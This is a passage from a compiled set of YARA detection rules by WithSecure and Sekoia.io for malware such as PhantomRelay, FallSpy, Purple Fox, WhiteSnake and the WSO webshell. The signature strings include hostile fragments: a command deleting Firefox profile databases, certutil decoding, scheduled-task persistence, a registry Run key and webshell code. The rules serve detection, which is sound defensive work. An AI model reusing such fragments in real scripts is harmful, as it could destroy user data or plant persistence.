		source_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/GREYVIBE/greyvibe.yara#L49-L59"
		license_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/LICENSE"
		logic_hash = "e00567601c35f15985e97cb37b272ecf6fbf928b78c192123f418810b0061a8e"
		score = 75
		quality = 75
		tags = ""

	strings:
		$a = "wmizzzz"
		$b = "runzzzz"

	condition:
		all of them
}

rule WITHSECURELABS_GREYVIBE_JSLOADER_2
{
	meta:
		description = "Detects common strings found across one of GREYVIBE's loaders (observed in PhantomMail campaign)"
		author = "WithSecure"
		id = "9901d2df-6539-51c6-a24d-c06a7e898a6a"
		date = "2026-05-28"
		modified = "2026-05-28"
		reference = "https://github.com/WithSecureLabs/iocs"
		source_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/GREYVIBE/greyvibe.yara#L61-L73"
		license_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/LICENSE"
		logic_hash = "c6fc0969bb62de731e9770447df565e427b03c69851708a0a30a4da20f176236"
		score = 75
		quality = 75
		tags = ""

	strings:
		$a = "// String Reconstruction"
		$b = "Math.cos"
		$c = "Math.sin"
		$d = ".join(\"\")"

	condition:
		all of them
}

rule WITHSECURELABS_Phantomrelay_Fingerprint
{
	meta:
		description = "Detects PhantomRelay's fingerprinting script"
		author = "WithSecure"
		id = "b7191fdf-f270-5949-bb54-a5dea2a6e2a0"
		date = "2026-05-28"
		modified = "2026-05-28"
		reference = "https://github.com/WithSecureLabs/iocs"
		source_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/GREYVIBE/greyvibe.yara#L75-L89"
		license_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/LICENSE"
		logic_hash = "88e2cf9106731fe9e7e76ed00a09e81828029e68e0e40ca58c8efad93e9e16b5"
		score = 75
		quality = 75
		tags = ""
		target_entity = "file"

	strings:
		$a1 = "$env:COMPUTERNAME"
		$a2 = "$env:USERNAME"
		$a3 = "$PID"
		$a4 = "Win32_Computer"
		$user_agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/534.36 (KHTML, like Gecko) Chrome/95.4.4476.124 Safari/537.36"

	condition:
		all of them
}

rule WITHSECURELABS_GREYVIBE_Phantomrelay_Watchdog : FILE
{
	meta:
		description = "Detects GREYVIBE's watchdog script for PhantomRelay"
		author = "WithSecure"
		id = "c59eef2e-22c8-5df2-aa81-111cce4d20c8"
		date = "2026-05-28"
		modified = "2026-05-28"
		reference = "https://github.com/WithSecureLabs/iocs"
		source_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/GREYVIBE/greyvibe.yara#L91-L103"
		license_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/LICENSE"
		logic_hash = "19d5fdaf2e2c98637971427761e316fd405a0f6d8e7f539dc9f72d20313ba43c"
		score = 75
		quality = 75
		tags = "FILE"

	strings:
		$a1 = "--headless"
		$a2 = "/watchdog"
		$a3 = "Register-ScheduledTask"
		$a4 = "DownloadFile"

	condition:
		filesize < 50KB and all of them
}

rule WITHSECURELABS_Legionrelay_Client
{
	meta:
		description = "Detects LegionRelay client script"
		author = "WithSecure"
		id = "ec6b7aae-414d-5e54-9fc0-6826c7e9e1b8"
		date = "2026-05-28"
		modified = "2026-05-28"
		reference = "https://github.com/WithSecureLabs/iocs"
		source_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/GREYVIBE/greyvibe.yara#L105-L119"
		license_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/LICENSE"
		logic_hash = "ba3fff2de891e880884434150f7a6331356a234ad0b2bc572e158a9b7ac03c0c"
		score = 75
		quality = 75
		tags = ""

	strings:
		$a1 = "powershell_ise"
		$a2 = "pwsh"
		$a3 = "/status"
		$a4 = "/commands?client_id="
		$a5 = "[^\\w\\-]"
		$a6 = "client_config.json"

	condition:
		all of them
}

rule WITHSECURELABS_Fallspy
{
	meta:
		description = "Detects FallSpy Android malware"
		author = "WithSecure"
		id = "8d0823be-3a64-5e2d-995c-0b2fccf77a98"
		date = "2026-05-28"
		modified = "2026-05-28"
		reference = "https://github.com/WithSecureLabs/iocs"
		source_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/GREYVIBE/greyvibe.yara#L121-L139"
		license_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/LICENSE"
		logic_hash = "29575182e5399930764cdc33d1a62d020618ad630a01d4f503a38a241069fe4d"
		score = 75
		quality = 75
		tags = ""

	strings:
		$a = "DataCollectorWork" fullword
		$b = "UpdateChecker" fullword
		$c = "/check_update?version="
		$e = "&call_logs=" fullword
		$f = "&sim_numbers=" fullword
		$g = "&wifi_ssid=" fullword
		$h = "Public IP: " fullword
		$i = "uploaded_hashes" fullword
		$n = "Android ID: " fullword
		$o = "Call Logs: " fullword

	condition:
		4 of them
}

rule WITHSECURELABS_Phantomrelay_Client : FILE
{
	meta:
		description = "Detects PhantomRelay client script"
		author = "WithSecure"
		id = "d65c65a3-beab-51cd-8700-1204ce40791e"
		date = "2026-05-28"
		modified = "2026-05-28"
		reference = "https://github.com/WithSecureLabs/iocs"
		source_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/GREYVIBE/greyvibe.yara#L141-L153"
		license_url = "https://github.com/WithSecureLabs/iocs/blob/1a8384468dd292c6d2c5114c32e42dc0da1f5ae1/LICENSE"
		logic_hash = "3d5ad744d1689b71604d55ec75a971f1a1f89c3f030c069a5ea205e4a3e4fac4"
		score = 75
		quality = 75
		tags = "FILE"

	strings:
		$a = ".idc"
		$b = ".cmd"
		$c = ".psh"
		$d = "WebSockets.ClientWebSocket"

	condition:
		filesize < 100KB and all of them
}

rule SEKOIA_Rootkit_Win_Purplefox_Svchost_Txt : FILE
{
	meta:
		description = "Detects Purple Fox payloads used during end-2021 and 2022 campaigns based on characteristics shared by TrendMicro details."
		author = "Sekoia.io"
		id = "e992d574-6a44-4bea-97e2-6d5579ce8d02"
		date = "2022-03-28"
		modified = "2024-12-19"
		reference = "https://www.trendmicro.com/en_us/research/22/c/purple-fox-uses-new-arrival-vector-and-improves-malware-arsenal.html"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/rootkit_win_purplefox_svchost_txt.yar#L1-L22"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "a1de949cb2e898ed031f5c796f7152af12dfae5431dfaf269f25ebe72f0ae004"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$str0 = "C:\\ProgramData\\dll.dll,luohua" wide
		$str1 = "C:\\ProgramData\\7z.exe" wide
		$str2 = "F:\\hidden-master\\x64\\Debug\\QAssist.pdb" ascii
		$str3 = "F:\\Root\\sources\\MedaiUpdateV8\\Release\\MedaiUpdateV8.pdb" ascii
		$str4 = "cmd.exe /c RunDll32.exe InetCpl.cpl,ClearMyTracksByProcess 255" ascii
		$str5 = "del /s /f %appdata%\\Mozilla\\Firefox\\Profiles\\*.db" ascii

	condition:
		4 of ( $str* ) and filesize > 7000KB and filesize < 9500KB
}

rule SEKOIA_Apt_Cloudatlas_Powershower_Variant : FILE
{
	meta:
		description = "Detects PowerShower"
		author = "Sekoia.io"
		id = "416d0cb0-bc59-47ae-8a98-d7b39f8108ab"
		date = "2023-12-20"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_cloudatlas_powershower_variant.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "7bcfafd5a52d685fe33715c8c3725d95947c65863902fde05cf85685a6bfeab8"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "[System.Text.Encoding]::" ascii wide
		$s2 = "{8}{9}{10}{11}{12}{13}{14}{15}{16}{17}{18}{19}{20}" ascii wide

	condition:
		filesize < 10KB and all of them
}

rule SEKOIA_Apt_Badmagic_Listfiles_Pshscript : FILE
{
	meta:
		description = "Detects BadMagic ListFiles powershell script"
		author = "Sekoia.io"
		id = "55f1c409-234e-4feb-91a3-9bf5c41ec2b8"
		date = "2023-05-15"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_badmagic_listfiles_pshscript.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "4401d31e4b0484776aab51c161a301fc4ee3e944a1669df763bd274014178368"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$env:USERPROFILE"
		$ = "-Include *.jpg, *.odt, *.doc, *.docx"

	condition:
		all of them and filesize < 1KB
}

rule SEKOIA_Downloader_Mac_Rustbucket_Swiftloader
{
	meta:
		description = "Detect the file com.EdoneViewer in the new version of RustBucker 2023-10"
		author = "Sekoia.io"
		id = "bdbc95db-5d58-4c96-91f9-34b653e67f50"
		date = "2023-12-05"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/downloader_mac_rustbucket_swiftloader.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "7c5bf60787bfd076c8806eaa4f1185f5b9fda69008376624ab3d17f207eb16a4"
		hash = "bc90adde92bd47b4de7d384e5b20c1a1791d603629bd0fcba4b550fb35e93216"
		hash = "c9a7b42c7b29ca948160f95f017e9e9ae781f3b981ecf6edbac943e52c63ffc8"
		logic_hash = "acb5b88f8af53cd3d83de0fd6c3049ce017f038dc7c8b31f70e65e60bf713dfb"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "/Users/ghost/Desktop/EdoneViewer/EdoneViewer/"
		$ = "EdoneViewerApp.swift"

	condition:
		1 of them
}

rule SEKOIA_Infostealer_Win_Whitesnake_Loader_Feb23 : FILE
{
	meta:
		description = "Finds WhiteSnake samples (loader module, bat file)"
		author = "Sekoia.io"
		id = "f81a8a96-6fd2-4f5c-8a56-ff66ff1a80d3"
		date = "2023-03-01"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/infostealer_win_whitesnake_loader_feb23.yar#L1-L23"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "c9d4414fb17c28a3ea2e75837732e1657bdc7b2df4a7ab34e458d659441759e8"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$str01 = "echo         Please wait... a while Loading data ...." ascii
		$str02 = "CERTUTIL -f -decode" ascii
		$str03 = "%Temp%\\build.exe" ascii
		$crt = "-----BEGIN CERTIFICATE-----" ascii
		$mz = "TVqQAAMAAAAEAAAA" ascii

	condition:
		($str01 in ( 0 .. 200 ) or $str02 in ( 0 .. 200 ) or $str03 in ( 0 .. 200 ) ) and $mz in ( @crt .. @crt + 50 ) and filesize < 100KB
}

rule SEKOIA_Storm_1811_Files_Dat
{
	meta:
		description = "Detects files used in a campaign performed by the intrusion set Storm-1811"
		author = "Sekoia.io"
		id = "8b14f276-0c39-422b-9b19-d96b139a7ae8"
		date = "2024-06-10"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/storm_1811_files_dat.yar#L1-L24"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "d1d5b76671cefe8b876ca8df50205a04ebbcd973f115919b901f6a7946492904"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "RuntimeBroker" ascii fullword
		$s2 = "InstallSpamFilters" ascii fullword
		$s3 = "newfile333.txt" ascii fullword
		$s4 = "Installing spam filter kb_outlook" ascii fullword
		$s5 = "s.zip" ascii fullword
		$s6 = "Update completed" ascii fullword
		$s7 = "Updates installed" ascii fullword
		$s8 = "update_log.tgz uploaded ok" ascii fullword
		$s9 = "HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" ascii fullword
		$s10 = "runtimebroker_connect" ascii fullword

	condition:
		5 of them
}

rule SEKOIA_Rat_Win_Lilith
{
	meta:
		description = "Detect the Lilith malware"
		author = "Sekoia.io"
		id = "944637e6-c4e4-423f-9f4c-a26b4fce3729"
		date = "2023-02-23"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/rat_win_lilith.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "ac2ad9e68616e6e7d07e105293545c96b72c956dbcf3c3bf317460cafc13be48"
		score = 75
		quality = 76
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = {55 6d 56 6e 55 58 56 6c 63 6e 6c 57 59 57 78 31 5a 55 56 34 51 51 3d 3d}
		$ = {67 65 74 61 64 64 72 69 6e 66 6f 3a 20 25 73}

	condition:
		all of them
}

rule SEKOIA_Apt_Oilrig_Webshell : FILE
{
	meta:
		description = "Detects a webshell used by OilRig"
		author = "Sekoia.io"
		id = "53955117-5176-4682-89ad-1503faba42aa"
		date = "2024-10-23"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_oilrig_webshell.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "0e0879bafa1becf7e4aef008229a79ab8e0c50eda03232abd5cbb8fc59f482d3"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "string d = com;"
		$ = "string p = fu;"
		$ = "#@rt12!@$$$nnMF##"
		$ = "messi(d)))"

	condition:
		2 of them and filesize < 80KB
}

rule SEKOIA_Rat_Win_Atharvan
{
	meta:
		description = "Detect Atharvan RAT"
		author = "Sekoia.io"
		id = "61347490-d281-4892-adba-89cf6187545f"
		date = "2023-02-23"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/rat_win_atharvan.yar#L1-L15"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "fee9a5a684b3e9bd629a0e87bdf63ba0c1fc1e970ca3b7fec8d7a4f2f60a355a"
		score = 75
		quality = 78
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = {44 3a 5c 72 61 6e 67 5c 54 4f 4f 4c 5c 33 52 41 54}

	condition:
		all of them
}

rule SEKOIA_Apt_Uac0154_Powershell_Infection_Chain_1 : FILE
{
	meta:
		description = "UAC-0154 Infection chain"
		author = "Sekoia.io"
		id = "428eb021-b37f-4db5-8cab-ca2f6dd2e202"
		date = "2023-10-02"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_uac0154_powershell_infection_chain_1.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "a849c397e7f61e41ea7e67a265717d7d66f6af42f3d1e930020d1433dd3aab18"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "command $es ="
		$ = "function isV"
		$ = "doIn;"
		$ = "System.IO.Comp"

	condition:
		all of them and filesize < 100KB
}

rule SEKOIA_Apt_Kimsuky_Sharpext_Jsexfil_Strings : FILE
{
	meta:
		description = "Detects the exfiltration JS code of SharpExt"
		author = "Sekoia.io"
		id = "c9ebd123-6450-4424-93d1-60322bd97bf6"
		date = "2022-07-29"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_kimsuky_sharpext_jsexfil_strings.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "37ea72b369baaced89f30f655901cc4a9d6a70d00cfca3b92a1015aca64d4e2c"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "var req_url" ascii fullword
		$ = "var newReqId" ascii fullword
		$ = "chrome.tabs.query" ascii fullword
		$ = "payload.message.flags = new Object();" ascii fullword

	condition:
		all of them and filesize < 50KB
}

rule SEKOIA_Apt_Muddywater_Manifestation_Backdoor : FILE
{
	meta:
		description = "Detects Muddys manifestation JScript backdoor"
		author = "Sekoia.io"
		id = "998fb0ab-73ed-41e5-b87e-f987b8f05a8c"
		date = "2022-01-13"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_muddywater_manifestation_backdoor.yar#L1-L20"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "477ed53ccd337dd21ab84b7d36b995a653d0aad6676e02cbe5e9f581bface253"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "/^\\s+|\\s+$/g" ascii
		$l2 = "while (1) {" ascii
		$l3 = { 57 53 63 72 69 70 74 2e 73 6c 65 65 70 28 ?? ?? 20 2a 20 31 30 30 30 29 3b }
		$s4 = ")+ key , false)" ascii
		$s5 = ")+ data , false)" ascii

	condition:
		filesize > 1000 and ( $l3 in ( @l2 .. @l2 + 300 ) ) and ( any of ( $s* ) )
}

rule SEKOIA_Webshell_Wso_Webshell_Strings
{
	meta:
		description = "Detects the WSO webshells"
		author = "Sekoia.io"
		id = "84340792-73a4-4d61-9957-6cfa1f6444a7"
		date = "2022-04-22"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/webshell_wso_webshell_strings.yar#L1-L20"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "4d6966a34dc8e7390913857144da106affea14668d1c2c11a05be62a6e625c8f"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "decrypt($str,$pwd){$pwd=base64_encode($pwd);"
		$ = "prototype(md5($_SERVER['HTTP_HOST'])"
		$ = "$_COOKIE[md5($_SERVER['HTTP_HOST'])."
		$ = "set(a,c,p1,p2,p3,charset)"
		$ = "(($p & 0x0008) ? (($p & 0x0400)"
		$ = "gcc','lcc','cc','ld','make','php"

	condition:
		3 of them
}

rule SEKOIA_Malware_Venom_Admin_Strings : FILE
{
	meta:
		description = "Detects Venom admin strings"
		author = "Sekoia.io"
		id = "4929340c-310b-4c59-a111-23409f973d22"
		date = "2022-08-29"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/malware_venom_admin_strings.yar#L1-L22"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "205f16b07f58290b2898de7a7dd1e20f3d7651d738f0b15bf810f9be66eedf3d"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "/admin/admin.go"
		$ = "/cli/interactive.go"
		$ = "/cli/cli.go"
		$ = "/dispather/sender.go"
		$ = "/dispather/proxy.go"
		$ = "/dispather/handler.go"
		$ = "/dispather/forward.go"
		$ = "/utils/reuse_port.go"

	condition:
		filesize < 11MB and 6 of them
}

rule SEKOIA_Generic_Sharpshooter_Payload_12 : FILE
{
	meta:
		description = "Detects payload created by SharpShooter"
		author = "Sekoia.io"
		id = "b69186cf-9825-4d90-be20-7caa9e7de61f"
		date = "2023-02-03"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_sharpshooter_payload_12.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "5c9692337c0dd533c7e49bd3850feedad93b256bc2fba45af6121f50ad83f4cc"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "ms.Write(ba, 0, (length / 4) * 3);"
		$ = "var serialized_obj = "
		$ = "d.DynamicInvoke(al.ToArray()).CreateInstance(entry_class);"
		$ = "var sc ="

	condition:
		all of them and filesize < 2MB
}

rule SEKOIA_Spyware_And_Bahamut
{
	meta:
		description = "Detect Bahamut's spyware based on common information gathering function names"
		author = "Sekoia.io"
		id = "d416997e-baf1-412c-bf39-905a6e19b65e"
		date = "2022-11-23"
		modified = "2024-12-19"
		reference = "https://www.welivesecurity.com/2022/11/23/bahamut-cybermercenary-group-targets-android-users-fake-vpn-apps/"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/spyware_and_bahamut.yar#L1-L20"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "c51dc2132c830c560aaeae4bf48e5f0d28c84b36d27840b5c2ba170d87f4afa5"
		hash = "d7e2cf642b236dba9ba0cbe5a9dc28baf22477973d5ce163e21ec40f5f26e078"
		logic_hash = "5f44c938fed9b32eaf183be979a67e0c7fde409e72875359105ad7ffb393893d"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "FbDao"
		$ = "SignalDao"
		$ = "conionDao"

	condition:
		all of them
}

rule SEKOIA_Hacktool_Ipmipwner_Strings : FILE
{
	meta:
		description = "Detects ipmiPwner script"
		author = "Sekoia.io"
		id = "2ac736b5-33bb-477f-a98c-57cc2744d251"
		date = "2023-12-08"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/hacktool_ipmipwner_strings.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "122311e1791d018f08f3d5ecdf2e0efe3aa5bb913b2c1ce6a3797e8ceb2676eb"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "{status} Using the list of users that the {lgcyan}script"
		$ = "--host 192.168.1.12 -p 624 -uW /opt/SecLists/Usernames/"

	condition:
		all of them and filesize < 10KB
}

rule SEKOIA_Rat_Win_Reverserat
{
	meta:
		description = "Detect SideCopy's ReverseRAT v3 observed in January 2023"
		author = "Sekoia.io"
		id = "8fbd395f-f44e-46d5-a942-7c7e88f37127"
		date = "2023-02-22"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/rat_win_reverserat.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "b277a824b2671f40298ce03586a2ccc0fca2a081a66230c57a3060c2028f13ee"
		hash = "8b87459483248d7b95424cd52b7d4f3031e89c6644adc2e167556e071d9ec3aa"
		logic_hash = "13a5a916e084996ce4d7840581250f7630652acdcad0f66e21763cb3a9cbccc3"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "SELECT maxclockspeed,  datawidth, name, manufacturer FROM Win32_Processor" wide
		$ = "select * from Win32_PhysicalMemory" wide
		$ = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall" wide

	condition:
		all of them
}

rule SEKOIA_Apt_Badmagic_Reco_Pshscript : FILE
{
	meta:
		description = "Detects BadMagic Reco powershell script"
		author = "Sekoia.io"
		id = "7a1b2d31-03b7-4a43-8f4e-ed38ba8e118e"
		date = "2023-05-15"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_badmagic_reco_pshscript.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "86369267545241f33c6fc7dab11eb06f71641d8e9cd0365ddcc676d4f4c9739b"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$headers = @{};"
		$ = "==ARP Cache=="
		$ = "ipconfig.me"
		$ = "-ComputerName $env:computername;"

	condition:
		all of them and filesize < 1KB
}

rule SEKOIA_Apt_Unc4990_Explorer_Ps1
{
	meta:
		description = "Detects powershell script (explorer.ps1)"
		author = "Sekoia.io"
		id = "2e1abbbf-f9b7-4147-b7da-3544cbc4a5f1"
		date = "2024-02-01"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_unc4990_explorer_ps1.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "5085f738e23b801c7e36408d189755086d91c0bb266af6738c80510eb85e598f"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s0 = "$(get-location).Path"
		$s1 = "+ \"\\Runtime Broker.exe"
		$s2 = "Start-Process -FilePath"
		$s3 = "-Wait;"
		$s4 = "Start-Sleep -s"

	condition:
		all of them and @s3- @s2 < 35
}

rule SEKOIA_Apt_Muddywater_Powershell_Reverse_Secure_Proxy
{
	meta:
		description = "Detects PowerShell Reverse Secure Proxy"
		author = "Sekoia.io"
		id = "b255f327-cb56-41b7-82f7-83ee23f791a5"
		date = "2023-11-14"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_muddywater_powershell_reverse_secure_proxy.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "6507bc030d60af5559492bbb02bc619646306ab06c9bd9d3f78ae6ce55307bda"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$CS.Read($buff,4,2) | Out-Null" ascii wide
		$ = "$DP = $buff[2]*256 + $buff[3]" ascii wide
		$ = "$PS3.BeginInvoke() | Out-Null" ascii wide

	condition:
		all of them
}

rule SEKOIA_Downloader_Win_Curl_Agent
{
	meta:
		description = "Detect the downloader used by Bluenoroff to install it CurlAgent"
		author = "Sekoia.io"
		id = "ddeb2d8f-1b10-4a33-b768-d19412e8551a"
		date = "2023-05-02"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
